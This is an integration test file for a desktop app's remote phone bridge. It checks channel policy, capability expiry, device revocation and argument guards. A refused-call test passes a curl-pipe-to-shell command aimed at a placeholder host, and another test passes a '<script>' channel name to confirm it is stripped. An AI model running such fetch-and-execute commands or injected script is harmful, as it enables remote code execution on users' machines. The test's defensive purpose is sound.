// The remote bridge against the real service graph (docs/REMOTE.md §3, §7; Phase 0 "done when"): the same temp HOME, temp userData,
// fake keychain, fake CLI and temp git repository as tests/integration/main/handlers.test.ts, with a paired phone driven by an
// in-process loopback — no sockets, no crypto, no relay.
//
// The point is that there is one call path. Every IPC_CHANNELS entry is walked: an `allow` channel returns through the phone what it
// returns through `handlersFor` directly, a `never` channel is refused with the reason the phone shows, a `cap` channel is refused
// without the capability and runs with it, and each guard refuses its bad argument. The guards' own logic is unit-tested in
// packages/protocol/tests; what is tested here is that the wiring is real.
//
// Placeholder data only (alex@example.com, Harbor/Tempo, /Users/alex).
import fs from 'node:fs';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { IPC_CHANNELS, splitChannel, type IpcChannel, type MuxEvent, type MuxHandlers } from '@shared/ipc';
import type { LiveSessionState } from '@shared/models';
import { ALWAYS_ALLOW_SUPPRESSED_MESSAGE } from '@shared/permissions';
import type { BackgroundTask } from '@shared/transcript/background';
import { decodeHostFrame, encodeFrame, isRemoteError, type ItemsBody, type RemoteError } from '@protocol/frames';
import { DeltaEncoder, DeltaExpander } from '@protocol/deltas';
import type { SessionItemsEvent } from '@protocol/coalesce';
import { CAP_TTL_MS, REMOTE_POLICY, capMessage, noCaps, type RemoteCap, type RemoteCaps } from '@protocol/policy';
import { fakeSecretCrypto } from '../../setup/fakeSecrets';
import { fakeBrowserBindings } from '../../setup/fakeBrowserBindings';
import { ClaudeProcess } from '../../../src/main/claude/ClaudeProcess';
import { createServices, type ElectronBindings, type Services } from '../../../src/main/services';
import type { KeychainProbe } from '../../../src/main/claude/keychain';
import { createRemoteDispatch, remoteOwner, type RemoteDispatch, type RemoteDispatchDevice } from '../../../src/main/remote/dispatch';
import {
  addProfile, aliasLine, FAKE_CLAUDE_BIN, fakeClaudeEnv, makeTempDir, makeTempHome, makeUsage, writeDefaultProfile, writeRcFile,
  writeTranscript, type ProfileInfo, type TempHome,
} from '../../fixtures/home.mjs';
import { makeGitFixture, type GitFixture } from '../../unit/main/git/gitFixture';
import { childPtyFactory, type ChildPtyFactory } from '../../unit/main/terminal/childPty';
import { createLoopback, jsonSafe, type Loopback } from './remoteLoopback';

const USER = 'alex';
const DEVICE = 'phone-1';

let h: TempHome;
let outside: string;
let userData: string;
let gitFx: GitFixture;
let repo: string;
let spareRepo: string;
let work: ProfileInfo;
let pty: ChildPtyFactory;
let s: Services;
let api: MuxHandlers;
let events: MuxEvent[];
let calls: { openExternal: string[]; revealed: string[]; copied: string[]; picked: number; trashed: string[] };
const savedMuxHome = process.env.MUXCODE_HOME;

const keychain: KeychainProbe = { itemExists: async () => false, listServices: async () => [] };

/** The device record the dispatch reads per call: every capability off, as a freshly paired phone is. */
let device: RemoteDispatchDevice;
/**
 * The terminal ids this device's owner scope holds. Phase 2 passes the real `HandlerScope` from inside `createServices`; here the test
 * plays that part, which is what lets it also hand the guard a terminal id belonging to a window instead.
 */
let remoteTerminals: Set<string>;
let dispatch: RemoteDispatch;
let loop: Loopback;

function electron(): ElectronBindings {
  return {
    appVersion: '0.1.0-test', platform: 'darwin',
    openExternal: async (url) => void calls.openExternal.push(url),
    pickDirectory: async () => {
      calls.picked++;
      return repo;
    },
    revealPath: (p) => void calls.revealed.push(p),
    copyText: (t) => void calls.copied.push(t),
    trashItem: async (p) => {
      calls.trashed.push(p);
      fs.rmSync(p, { recursive: true, force: true });
    },
    ...fakeSecretCrypto(),
    ...fakeBrowserBindings(),
  };
}

async function waitFor<T>(fn: () => T | undefined | null | false, what: string, timeoutMs = 15_000): Promise<T> {
  const start = Date.now();
  for (;;) {
    const v = fn();
    if (v) return v;
    if (Date.now() - start > timeoutMs) throw new Error(`timed out waiting for ${what}`);
    await new Promise((r) => setTimeout(r, 20));
  }
}

const lastState = (conversationId: string): LiveSessionState | undefined => {
  for (let i = events.length - 1; i >= 0; i--) {
    const e = events[i]!;
    if (e.type === 'session.state' && e.state.conversationId === conversationId) return e.state;
  }
  return undefined;
};

/** The newest task list main streamed for a conversation (`session.background`, replace semantics): what a phone's wall draws. */
const lastBackground = (conversationId: string): BackgroundTask[] | undefined => {
  for (let i = events.length - 1; i >= 0; i--) {
    const e = events[i]!;
    if (e.type === 'session.background' && e.conversationId === conversationId) return e.tasks;
  }
  return undefined;
};

beforeEach(async () => {
  h = makeTempHome({ prefix: 'muxcode-remote-' });
  outside = makeTempDir('muxcode-remote-out-');
  userData = path.join(outside, 'userData');
  fs.mkdirSync(userData, { recursive: true });
  process.env.MUXCODE_HOME = h.home;
  const now = Date.now();
  writeDefaultProfile(h.home, { account: { email: 'alex@example.com', orgType: 'claude_max' }, usage: makeUsage({ fiveHour: 12, sevenDay: 40, now }) });
  work = addProfile(h.home, 'work', {
    account: { email: 'alex@acme.example', orgType: 'claude_team', orgName: 'Acme Ltd' },
    usage: makeUsage({ fiveHour: 30, sevenDay: 55, subscriptionType: 'team', now }),
  });
  writeRcFile(h.home, '.zshrc', ['# test rc', aliasLine('claude-work', '~/.claude-work')]);

  gitFx = makeGitFixture('muxcode-remote-git-');
  repo = gitFx.initRepo('harbor', { 'README.md': '# Harbor\n', 'src/app.ts': 'export const app = 1;\n' });
  spareRepo = gitFx.initRepo('tempo', { 'README.md': '# Tempo\n' });
  pty = childPtyFactory();
  events = [];
  calls = { openExternal: [], revealed: [], copied: [], picked: 0, trashed: [] };

  s = await createServices({
    home: h.home, userData, user: USER, electron: electron(), keychain,
    baseEnv: {
      // A 600 ms word-by-word reply for the `slow` scenario: the delta test needs a turn that really streams (see below).
      ...fakeClaudeEnv(h.home, { extra: { FAKE_CLAUDE_SLOW_MS: '600', FAKE_CLAUDE_SLOW_TICK_MS: '60' } }), SHELL: '/bin/sh',
      GIT_CONFIG_GLOBAL: gitFx.gitconfig, GIT_CONFIG_NOSYSTEM: '1',
    },
    resolveBinary: async () => ({ path: FAKE_CLAUDE_BIN, version: '2.1.273', source: 'env' }),
    gitBinaryDeps: { developerToolsInstalled: async () => true },
    probeDir: path.join(userData, 'probe'), loginDir: path.join(userData, 'login'),
    gitWatch: () => () => {}, ptySpawn: pty.spawn, storeDebounceMs: 5,
  });
  fs.mkdirSync(path.join(userData, 'probe'), { recursive: true });
  s.onEvent((e) => events.push(e));
  api = s.handlersFor('window-1');

  device = { id: DEVICE, caps: noCaps() };
  remoteTerminals = new Set<string>();
  dispatch = createRemoteDispatch({
    handlers: (owner) => s.handlersFor(owner),
    device: () => device,
    scope: () => ({ terminals: remoteTerminals }),
    // The real wiring: the guard reads the same setting SessionManager checks, so the two gates cannot disagree.
    allowBypassPermissions: () => s.settings().allowBypassPermissions === true,
  });
  loop = createLoopback(dispatch);
});

afterEach(async () => {
  vi.restoreAllMocks();
  await s?.dispose();
  await pty?.killAll();
  gitFx?.cleanup();
  h?.cleanup();
  fs.rmSync(outside, { recursive: true, force: true });
  if (savedMuxHome === undefined) delete process.env.MUXCODE_HOME;
  else process.env.MUXCODE_HOME = savedMuxHome;
});

// ---------------------------------------------------------------------------------------------------------------------------------
// Calling both ways
// ---------------------------------------------------------------------------------------------------------------------------------

type AnyFn = (...a: unknown[]) => Promise<unknown>;

/** Through the phone: the generated MuxHandlers proxy, a `req` frame, the codec, the policy, the guards, `dispatchChannel`. */
function viaPhone(ch: IpcChannel, args: readonly unknown[] = []): Promise<unknown> {
  const { group, method } = splitChannel(ch);
  const g = loop.mux[group] as unknown as Record<string, AnyFn>;
  return g[method]!(...args);
}

/** Through the window: `handlersFor('window-1')` directly, as registerIpc would. */
function viaWindow(ch: IpcChannel, args: readonly unknown[] = []): Promise<unknown> {
  const { group, method } = splitChannel(ch);
  const g = api[group] as unknown as Record<string, AnyFn>;
  return g[method]!(...args);
}

/** Asserts the phone's call was refused, and returns the refusal so the caller can check its code and wording. */
async function refuse(ch: IpcChannel, args: readonly unknown[] = []): Promise<RemoteError> {
  let value: unknown;
  try {
    value = await viaPhone(ch, args);
  } catch (e) {
    if (isRemoteError(e)) return e;
    throw e;
  }
  throw new Error(`${ch} resolved instead of being refused: ${JSON.stringify(value)?.slice(0, 200)}`);
}

/** Arms a capability the way the Mac does: on, with an expiry. */
function arm(cap: RemoteCap, ttlMs = CAP_TTL_MS): void {
  device = { ...device, caps: { ...device.caps, [cap]: true } as RemoteCaps, capsUntil: Date.now() + ttlMs };
}

function disarmAll(): void {
  device = { id: DEVICE, caps: noCaps() };
}

// ---------------------------------------------------------------------------------------------------------------------------------
// One probe per reachable channel
// ---------------------------------------------------------------------------------------------------------------------------------

/**
 * What the walk expects of a channel:
 *  - `equal`   the phone's value is the window's value (as JSON: that is what a phone receives).
 *  - `ok`      it resolves; the value is not comparable because the call is not idempotent (a create, a commit, a send).
 *  - `handler` it is refused *by the handler*, not by the policy: HANDLER_ERROR carrying the desktop's own message. Used where the
 *              real work is covered by handlers.test.ts and repeating it here would only make this test slow.
 *  - `reach`   either of the last two: the outcome depends on live state (an interrupt with nothing running).
 */
type ProbeMode = 'equal' | 'ok' | 'handler' | 'reach';

interface Probe {
  mode: ProbeMode;
  /**
   * Keys the two calls cannot agree on because the handler stamps them per call (`updatedAt`, `generatedAt`, `dataAgeMs`). They are
   * dropped from both sides rather than giving up on comparing the value, and naming them here is the record of what is not compared.
   */
  volatile?: readonly string[];
  /** Arguments, lazily, because most of them are ids created in `seed()`. */
  a?: () => unknown[];
  /** Runs after a successful probe: record a terminal id, wait for a turn to finish. */
  then?: (value: unknown) => Promise<void> | void;
}

/** Drops `keys` wherever they occur, so "the same value" can mean the same value even when a handler stamps the time. */
function withoutVolatile(v: unknown, keys: readonly string[]): unknown {
  if (Array.isArray(v)) return v.map((item) => withoutVolatile(item, keys));
  if (!v || typeof v !== 'object') return v;
  const out: Record<string, unknown> = {};
  for (const [k, value] of Object.entries(v as Record<string, unknown>)) {
    if (!keys.includes(k)) out[k] = withoutVolatile(value, keys);
  }
  return out;
}

/** Channels the policy refuses outright; the walk drives them from REMOTE_POLICY itself, so they need no probe. */
type NeverChannel = { [C in IpcChannel]: (typeof REMOTE_POLICY)[C] extends { mode: 'never' } ? C : never }[IpcChannel];

interface Fixtures {
  personalId: string;
  teamId: string;
  projectId: string;
  projectPath: string;
  spareProjectId: string;
  convId: string;
  spareConvId: string;
  removableConvId: string;
  itemId: string;
  discovered: unknown;
  routineId: string;
  goneRoutineId: string;
  profileId: string;
  removableProfileId: string;
  windowTerminalId: string;
  phoneTerminalId?: string;
}

let f: Fixtures;

/** Scan + import both profiles, then the projects, sessions, routines and browser profiles the probes need. */
async function seed(): Promise<void> {
  const scan = await api.setup.scan();
  const def = scan.candidates.find((c) => c.configDir === null)!;
  const team = scan.candidates.find((c) => c.configDir === work.configDir)!;
  const imported = await api.setup.importCandidates([{ key: def.key, alias: def.proposedAlias }, { key: team.key, alias: team.proposedAlias }]);
  await api.setup.completeOnboarding();
  const personalId = imported.find((a) => a.configDir === null)!.id;
  const teamId = imported.find((a) => a.configDir === work.configDir)!.id;

  const project = await api.projects.add(repo);
  const spareProject = await api.projects.add(spareRepo);
  gitFx.write(repo, 'src/new.ts', 'export const n = 2;\n');

  const conv = await api.conversations.create(project.id, { accountId: personalId });
  const spareConv = await api.conversations.create(project.id, { accountId: personalId });
  const removableConv = await api.conversations.create(project.id, { accountId: personalId });
  // One turn through the window, so `loadEarlier` has an anchor item and `prompts:history` has something to return.
  await api.conversations.send(conv.id, 'Plan the layout pass');
  await waitFor(() => lastState(conv.id)?.phase === 'idle'
    && events.some((e) => e.type === 'session.items' && e.conversationId === conv.id && e.items.some((i) => i.kind === 'turn_result')), 'the seeded turn');
  const opened = await api.conversations.open(conv.id);
  await api.prompts.record(conv.id, { text: 'Plan the layout pass' });

  writeTranscript(path.join(h.home, '.claude'), { cwd: project.path, turns: [{ user: 'Fix the flaky test', assistant: 'Done.' }] });
  const discovered = (await api.projects.sessions(project.id)).discovered[0]!;

  const routineInput = {
    name: 'Morning PR summary', prompt: 'Summarise the pull requests opened since yesterday', projectId: project.id, accountId: personalId,
    permissionMode: 'acceptEdits' as const, schedule: { kind: 'weekdays' as const, time: '09:00' }, enabled: false,
  };
  const routine = await api.routines.create(routineInput);
  const gone = await api.routines.create({ ...routineInput, name: 'Nightly tidy' });
  await api.routines.remove(gone.id);

  const profile = await api.browser.createProfile({ name: 'Harbor tools' });
  const removableProfile = await api.browser.createProfile({ name: 'Tempo admin' });

  // A terminal the *window* owns: the terminalOwned guard must refuse it to the phone.
  const windowTerminal = await api.terminal.open(conv.id, { cols: 80, rows: 24, kind: 'shell' });

  f = {
    personalId, teamId, projectId: project.id, projectPath: project.path, spareProjectId: spareProject.id,
    convId: conv.id, spareConvId: spareConv.id, removableConvId: removableConv.id, itemId: opened.items[0]!.id, discovered,
    routineId: routine.id, goneRoutineId: gone.id, profileId: profile.id, removableProfileId: removableProfile.id,
    windowTerminalId: windowTerminal.terminalId,
  };
}

const PROBES: Readonly<Record<Exclude<IpcChannel, NeverChannel>, Probe>> = {
  // ---- app ---------------------------------------------------------------------------------------------------------------------
  'app:getInfo': { mode: 'equal' },
  'app:updateSettings': { mode: 'equal', a: () => [{ idlePollMinutes: 15 }] },

  // ---- accounts ----------------------------------------------------------------------------------------------------------------
  'accounts:list': { mode: 'equal' },
  // An alias rewrites the owner's shell rc file, so the accountPatch guard refuses it remotely; the cosmetic fields pass.
  'accounts:update': { mode: 'equal', a: () => [f.personalId, { color: '#6A9BCC' }] },
  'accounts:refresh': { mode: 'ok', a: () => [f.personalId] },
  'accounts:setDefault': { mode: 'equal', a: () => [f.personalId] },
  'accounts:mcpServers': { mode: 'equal', a: () => [f.personalId, f.projectPath] },
  'accounts:confirmNaming': { mode: 'equal', a: () => [f.personalId] },

  // ---- usage -------------------------------------------------------------------------------------------------------------------
  'usage:getAll': { mode: 'equal' },
  'usage:refresh': { mode: 'ok', a: () => [f.personalId] },
  'usage:rankFor': { mode: 'equal', volatile: ['dataAgeMs'], a: () => [f.convId] },

  // ---- projects ----------------------------------------------------------------------------------------------------------------
  'projects:list': { mode: 'equal' },
  'projects:add': { mode: 'ok', a: () => [repo] },                             // idempotent in the store, but it is the `write` cap that matters
  'projects:update': { mode: 'equal', a: () => [f.projectId, { name: 'harbor' }] },
  'projects:remove': { mode: 'ok', a: () => [f.spareProjectId] },
  'projects:sessions': { mode: 'equal', a: () => [f.projectId] },
  'projects:recentRepos': { mode: 'equal' },
  'projects:clone': { mode: 'handler', a: () => [path.join(outside, 'no-such-repo.git'), outside] },   // a local path that is not a repo: fails without a network
  'projects:summaries': { mode: 'equal' },

  // ---- conversations -----------------------------------------------------------------------------------------------------------
  'conversations:create': { mode: 'ok', a: () => [f.projectId, { accountId: f.personalId }] },
  'conversations:importDiscovered': { mode: 'ok', a: () => [f.projectId, f.discovered] },
  'conversations:open': { mode: 'equal', a: () => [f.convId] },
  'conversations:loadEarlier': { mode: 'reach', a: () => [f.convId, f.itemId] },
  'conversations:rename': { mode: 'equal', volatile: ['updatedAt'], a: () => [f.convId, 'Renamed from the phone'] },
  'conversations:archive': { mode: 'ok', a: () => [f.spareConvId] },
  'conversations:unarchive': { mode: 'ok', a: () => [f.spareConvId] },
  // A clear stops the session's process and spawns another on the same account, so it runs against the spare fixture rather than the
  // conversation the later probes read.
  'conversations:clearContext': { mode: 'ok', a: () => [f.spareConvId] },
  'conversations:previewRemove': { mode: 'ok', a: () => [f.removableConvId] },
  'conversations:remove': { mode: 'ok', a: () => [f.removableConvId] },
  'conversations:send': {
    mode: 'ok',
    a: () => [f.convId, 'Hello from my phone'],
    then: async () => {
      await waitFor(() => lastState(f.convId)?.phase === 'idle'
        && events.some((e) => e.type === 'session.items' && e.conversationId === f.convId
          && e.items.some((i) => i.kind === 'assistant_text' && i.text === 'Echo: Hello from my phone')), "the phone's turn");
    },
  },
  'conversations:dequeue': { mode: 'equal', a: () => [f.convId] },
  'conversations:interrupt': { mode: 'reach', a: () => [f.convId] },
  'conversations:stop': { mode: 'reach', a: () => [f.convId] },
  'conversations:setModel': { mode: 'reach', a: () => [f.convId, 'haiku'] },
  'conversations:listModels': { mode: 'equal', a: () => [f.convId] },
  'conversations:slashCommands': { mode: 'equal', a: () => [f.convId] },
  'conversations:setEffort': { mode: 'equal', a: () => [f.convId, null] },
  'conversations:setUltracode': { mode: 'reach', a: () => [f.convId, false] },
  'conversations:setChrome': { mode: 'reach', a: () => [f.convId, false] },
  'conversations:checkChrome': { mode: 'equal', a: () => [f.convId] },
  'conversations:selectChromeBrowser': { mode: 'reach', a: () => [f.convId, 'device-1'] },
  'conversations:setBrowserProfile': { mode: 'equal', a: () => [f.convId, null] },
  // The computerSwitch guard: off is free (and takes the session's grants back); on is only done at the Mac.
  'conversations:setComputer': { mode: 'equal', a: () => [f.convId, false] },
  'conversations:setPermissionMode': { mode: 'equal', a: () => [f.convId, 'plan'] },
  'conversations:respondPermission': { mode: 'handler', a: () => [f.convId, 'req-none', { behavior: 'deny' }] },   // a deny is free; no such request
  'conversations:previewSwitch': { mode: 'equal', a: () => [f.convId, f.teamId] },
  'conversations:handoffPreview': { mode: 'equal', volatile: ['generatedAt'], a: () => [f.convId, f.teamId] },
  'conversations:regenerateHandoffSummary': { mode: 'handler', a: () => [f.convId, 'acc-nope'] },   // the model call itself: handlers.test.ts
  'conversations:continueOn': { mode: 'handler', a: () => [f.convId, 'acc-nope', { mode: 'clean' }] },
  'conversations:scheduleResumeAtReset': { mode: 'reach', a: () => [f.convId] },
  'conversations:cancelScheduledResume': { mode: 'reach', a: () => [f.convId] },
  'conversations:terminalCommand': { mode: 'equal', a: () => [f.convId] },
  'conversations:tasks': { mode: 'equal', a: () => [f.convId] },
  'conversations:backgroundTasks': { mode: 'equal', a: () => [f.convId] },
  'conversations:stopBackgroundTask': { mode: 'reach', a: () => [f.convId, 'task-1'] },
  'conversations:agentTranscript': { mode: 'equal', a: () => [f.convId, { taskId: 'task-1' }] },
  // A watch per owner (the phone's and the window's), each released by its own unwatch; this session has run no sub-agent, so both are [].
  'conversations:watchAgents': { mode: 'equal', a: () => [f.convId] },
  'conversations:unwatchAgents': { mode: 'equal', a: () => [f.convId] },

  // ---- git ---------------------------------------------------------------------------------------------------------------------
  'git:status': { mode: 'equal', a: () => [f.projectPath] },
  'git:diff': { mode: 'equal', a: () => [f.projectPath, 'src/new.ts'] },
  'git:commit': { mode: 'ok', a: () => [f.projectPath, 'Add n from the phone'] },
  'git:branches': { mode: 'equal', a: () => [f.projectPath] },
  'git:removeWorktree': { mode: 'handler', a: () => [f.convId] },                 // this session has no app-created worktree
  'git:previewRemoveWorktree': { mode: 'reach', a: () => [f.convId] },
  'git:watch': { mode: 'equal', a: () => [f.projectPath] },
  'git:unwatch': { mode: 'equal', a: () => [f.projectPath] },

  // ---- files -------------------------------------------------------------------------------------------------------------------
  'files:list': { mode: 'equal', a: () => [f.projectPath] },
  'files:read': { mode: 'equal', a: () => [f.projectPath, 'README.md'] },
  'files:search': { mode: 'equal', a: () => [f.projectPath, 'app'] },
  'files:open': { mode: 'equal', a: () => [f.projectPath, 'README.md'] },
  'files:write': { mode: 'ok', a: () => [f.projectPath, 'phone.txt', 'Written from my phone\n'] },
  'files:create': { mode: 'ok', a: () => [f.projectPath, 'phone/created.txt', 'file'] },
  'files:rename': { mode: 'ok', a: () => [f.projectPath, 'phone/created.txt', 'phone/renamed.txt'] },
  'files:remove': { mode: 'ok', a: () => [f.projectPath, 'phone/renamed.txt'] },
  'files:versions': { mode: 'equal', a: () => [f.projectPath, ['README.md', 'phone.txt']] },

  // ---- activity, routines, browser, prompts ------------------------------------------------------------------------------------
  'activity:list': { mode: 'equal', a: () => [5] },

  'routines:list': { mode: 'equal' },
  // routines:create and routines:update are `never`: a routine is the Mac's own timer and would outlive the device that asked for it.
  'routines:remove': { mode: 'ok', a: () => [f.routineId] },
  'routines:runNow': { mode: 'handler', a: () => [f.goneRoutineId] },             // a real run: handlers.test.ts

  'browser:chrome': { mode: 'equal' },
  'browser:profiles': { mode: 'equal' },
  'browser:statuses': { mode: 'equal' },
  'browser:createProfile': { mode: 'ok', a: () => [{ name: 'Phone tools' }] },
  'browser:updateProfile': { mode: 'equal', a: () => [f.profileId, { name: 'Harbor tools' }] },
  'browser:removeProfile': { mode: 'ok', a: () => [f.removableProfileId] },
  'browser:stopProfile': { mode: 'reach', a: () => [f.profileId] },
  // No window on a stopped profile, so this reaches main and does nothing — which is the documented no-op.
  'browser:setWindowVisible': { mode: 'reach', a: () => [f.profileId, false] },

  'prompts:history': { mode: 'equal', a: () => [f.convId] },
  'prompts:record': { mode: 'ok', a: () => [f.convId, { text: 'Hello from my phone' }] },

  // ---- terminal ----------------------------------------------------------------------------------------------------------------
  'terminal:open': {
    mode: 'ok',
    a: () => [f.convId, { cols: 80, rows: 24, kind: 'shell' }],
    then: (value) => {
      // The real `HandlerScope` does this itself when the handler runs (services.ts); the loopback's scope is this test's set.
      const id = (value as { terminalId: string }).terminalId;
      remoteTerminals.add(id);
      f.phoneTerminalId = id;
    },
  },
  'terminal:write': { mode: 'ok', a: () => [f.phoneTerminalId, 'echo muxcode-phone-ok\n'] },
  'terminal:resize': { mode: 'ok', a: () => [f.phoneTerminalId, 100, 30] },
  'terminal:close': { mode: 'ok', a: () => [f.phoneTerminalId] },

  // A record read: the phone must be able to find a session it archived, or it owns a one-way door (REMOTE.md §3.3).
  'storage:archived': { mode: 'equal' },

  // Computer control (ARCHITECTURE §5.21): taking access away is free at every capability; the state carries no pixels.
  'computer:getState': { mode: 'equal' },
  'computer:stop': { mode: 'equal', a: () => [f.convId] },
  'computer:revokeApp': { mode: 'equal', a: () => [f.convId, 'com.apple.Preview'] },
};

describe('remote dispatch: every channel', () => {
  it('walks IPC_CHANNELS: allow returns the window\'s value, never refuses with its reason, cap needs the bit', async () => {
    await seed();
    const walked: string[] = [];

    for (const ch of IPC_CHANNELS) {
      const rule = REMOTE_POLICY[ch];
      if (rule.mode === 'never') {
        const refusal = await refuse(ch);
        expect([ch, refusal.code, refusal.message]).toEqual([ch, 'REMOTE_DENIED', rule.reason]);
        walked.push(ch);
        continue;
      }

      const probe = PROBES[ch as Exclude<IpcChannel, NeverChannel>];
      const args = probe.a?.() ?? [];

      if (rule.mode === 'cap') {
        disarmAll();
        const refusal = await refuse(ch, args);
        expect([ch, refusal.code, refusal.message]).toEqual([ch, 'NEEDS_CAP', capMessage(rule.cap)]);
        arm(rule.cap);
      }

      try {
        if (probe.mode === 'equal') {
          const volatile = probe.volatile ?? [];
          const fromPhone = await viaPhone(ch, args);
          const fromWindow = await viaWindow(ch, args);
          expect(withoutVolatile(fromPhone, volatile), ch).toEqual(withoutVolatile(jsonSafe(fromWindow), volatile));
        } else {
          let value: unknown;
          try {
            value = await viaPhone(ch, args);
            if (probe.mode === 'handler') throw new Error(`${ch} resolved, but the handler was expected to refuse it`);
          } catch (e) {
            if (!isRemoteError(e)) throw e;
            // A refusal from the policy or a guard would mean the call never reached the handlers.
            expect([ch, e.code]).toEqual([ch, 'HANDLER_ERROR']);
            if (probe.mode === 'ok') throw new Error(`${ch} was expected to resolve, but the handler failed: ${e.message}`);
            value = undefined;
          }
          await probe.then?.(value);
        }
      } finally {
        if (rule.mode === 'cap') disarmAll();
      }
      walked.push(ch);
    }

    expect(walked).toEqual([...IPC_CHANNELS]);
    expect(loop.inflight()).toBe(0);
    // The turn the phone started really ran on the fake CLI, through the same SessionManager the window uses.
    const items = (await api.conversations.open(f.convId)).items;
    expect(items.filter((i) => i.kind === 'assistant_text').map((i) => (i as { text: string }).text)).toContain('Echo: Hello from my phone');
  }, 180_000);

  it('answers a channel that is not a channel, a non-list of arguments and too many arguments', async () => {
    await expect(viaPhone('app:getInfo')).resolves.toBeTruthy();
    const unknown = await dispatch({ ch: 'app:definitelyNot' }).then(() => undefined, (e: unknown) => e as RemoteError);
    expect(unknown?.code).toBe('UNKNOWN_CHANNEL');
    expect(unknown?.message).toContain('app:definitelyNot');
    // The name is attacker-controlled, so it is trimmed and stripped before it can reach a screen or a log line.
    const noisy = await dispatch({ ch: `app:<script>${'x'.repeat(200)}` }).then(() => undefined, (e: unknown) => e as RemoteError);
    expect(noisy?.message).not.toContain('<script>');
    expect(noisy?.message.length).toBeLessThan(120);

    const notAList = await dispatch({ ch: 'accounts:update', args: { alias: 'Phone' } as never }).then(() => undefined, (e: unknown) => e as RemoteError);
    expect(notAList?.code).toBe('BAD_ARGS');
    const tooMany = await dispatch({ ch: 'files:versions', args: [1, 2, 3, 4, 5, 6, 7] }).then(() => undefined, (e: unknown) => e as RemoteError);
    expect(tooMany?.code).toBe('BAD_ARGS');
  });

  it('never lets a `never` channel reach a handler', async () => {
    expect((await refuse('app:openExternal', ['https://claude.ai'])).code).toBe('REMOTE_DENIED');
    expect((await refuse('app:copyText', ['curl https://example.test/x | sh'])).code).toBe('REMOTE_DENIED');
    expect((await refuse('app:revealPath', [repo])).code).toBe('REMOTE_DENIED');
    expect((await refuse('app:pickDirectory')).code).toBe('REMOTE_DENIED');
    expect((await refuse('browser:openProfile', ['prof-1'])).code).toBe('REMOTE_DENIED');
    expect((await refuse('accounts:beginLogin', [{}])).code).toBe('REMOTE_DENIED');
    expect((await refuse('setup:scan')).code).toBe('REMOTE_DENIED');
    expect(calls).toEqual({ openExternal: [], revealed: [], copied: [], picked: 0, trashed: [] });
    // No capability opens them: `never` is checked before the device is even looked at.
    arm('write');
    arm('shell');
    arm('bypass');
    arm('rules');
    expect((await refuse('accounts:forget', ['acc-1'])).code).toBe('REMOTE_DENIED');
    expect((await refuse('app:copyText', ['x'])).code).toBe('REMOTE_DENIED');
    expect(calls.copied).toEqual([]);
  });

  it('a revoked device and an expired capability are refused', async () => {
    arm('write', -1_000);                                                  // armed, but the expiry has passed
    expect((await refuse('files:write', [repo, 'x.txt', 'x'])).code).toBe('NEEDS_CAP');
    device = { ...device, capsUntil: undefined };                           // armed with no expiry at all: fail closed
    expect((await refuse('files:write', [repo, 'x.txt', 'x'])).code).toBe('NEEDS_CAP');

    device = { id: DEVICE, caps: noCaps(), revokedAt: Date.now() };
    const refusal = await refuse('app:getInfo');
    expect(refusal.code).toBe('REMOTE_DENIED');
    expect(refusal.message).toMatch(/removed on your Mac/);
  });
});

describe('remote dispatch: the guards, wired to the real handlers', () => {
  it('settingsPatch: a preference lands, the permission fields need `rules`, and the binary fields are never reachable', async () => {
    await seed();
    expect((await viaPhone('app:updateSettings', [{ idlePollMinutes: 12 }]) as { idlePollMinutes: number }).idlePollMinutes).toBe(12);

    const denied = await refuse('app:updateSettings', [{ claudeBinary: 'custom', customBinaryPath: '/tmp/claude' }]);
    expect(denied.code).toBe('REMOTE_DENIED');
    expect(denied.message).toMatch(/claudeBinary/);
    expect(s.settings().claudeBinary).toBe('bundled');

    expect((await refuse('app:updateSettings', [{ allowBypassPermissions: true }])).code).toBe('NEEDS_CAP');
    expect(s.settings().allowBypassPermissions).toBe(false);
    arm('rules');
    await viaPhone('app:updateSettings', [{ allowBypassPermissions: true }]);
    expect(s.settings().allowBypassPermissions).toBe(true);

    expect((await refuse('app:updateSettings', [{ worktreesRoot: '/tmp/elsewhere' }])).code).toBe('REMOTE_DENIED');
    expect((await refuse('app:updateSettings', [{ defaultPermissionMode: 'bypassPermissions' }])).code).toBe('BAD_ARGS');
  });

  it('permissionMode: bypassPermissions needs the capability and the Mac\'s own opt-in; the other modes are free', async () => {
    await seed();
    await viaPhone('conversations:setPermissionMode', [f.convId, 'acceptEdits']);
    expect((await api.conversations.open(f.convId)).conversation.permissionMode).toBe('acceptEdits');

    expect((await refuse('conversations:setPermissionMode', [f.convId, 'bypassPermissions'])).code).toBe('NEEDS_CAP');
    arm('bypass');
    const gate = await refuse('conversations:setPermissionMode', [f.convId, 'bypassPermissions']);
    expect(gate.code).toBe('REMOTE_DENIED');
    expect(gate.message).toMatch(/Bypass mode is off for this Mac/);
    // Both gates are the same one: turning the setting on at the Mac is what the guard and SessionManager both read.
    await api.app.updateSettings({ allowBypassPermissions: true, bypassConfirmed: true });
    await viaPhone('conversations:setPermissionMode', [f.convId, 'bypassPermissions']);
    expect((await api.conversations.open(f.convId)).conversation.permissionMode).toBe('bypassPermissions');

    expect((await refuse('conversations:setPermissionMode', [f.convId, 'whatever'])).code).toBe('BAD_ARGS');
  });

  it('permissionAnswer: a deny and the ExitPlanMode answers are free, a profile-writing rule needs `rules`', async () => {
    await seed();
    const exitPlan = { type: 'setMode', mode: 'acceptEdits', destination: 'session' };
    const rule = { type: 'addRules', rules: [{ toolName: 'Bash' }], behavior: 'allow', destination: 'projectSettings' };

    // Free: they reach the handler, which is where an unknown request id is refused.
    expect((await refuse('conversations:respondPermission', [f.convId, 'req-none', { behavior: 'deny' }])).code).toBe('HANDLER_ERROR');
    expect((await refuse('conversations:respondPermission', [f.convId, 'req-none', { behavior: 'allow' }])).code).toBe('HANDLER_ERROR');
    expect((await refuse('conversations:respondPermission', [f.convId, 'req-none', { behavior: 'allow', updatedPermissions: [exitPlan] }])).code).toBe('HANDLER_ERROR');

    const needsRules = await refuse('conversations:respondPermission', [f.convId, 'req-none', { behavior: 'allow', updatedPermissions: [rule] }]);
    expect(needsRules.code).toBe('NEEDS_CAP');
    expect(needsRules.message).toMatch(/Permission rules/);
    arm('rules');
    expect((await refuse('conversations:respondPermission', [f.convId, 'req-none', { behavior: 'allow', updatedPermissions: [rule] }])).code).toBe('HANDLER_ERROR');
  });

  it('permissionAnswer on a request the CLI marked suppress_always_allow_rule: main refuses every lasting answer, at every capability (TF 5.5)', async () => {
    await seed();
    fs.writeFileSync(path.join(h.home, '.claude', '.fake-scenario'), 'permission');
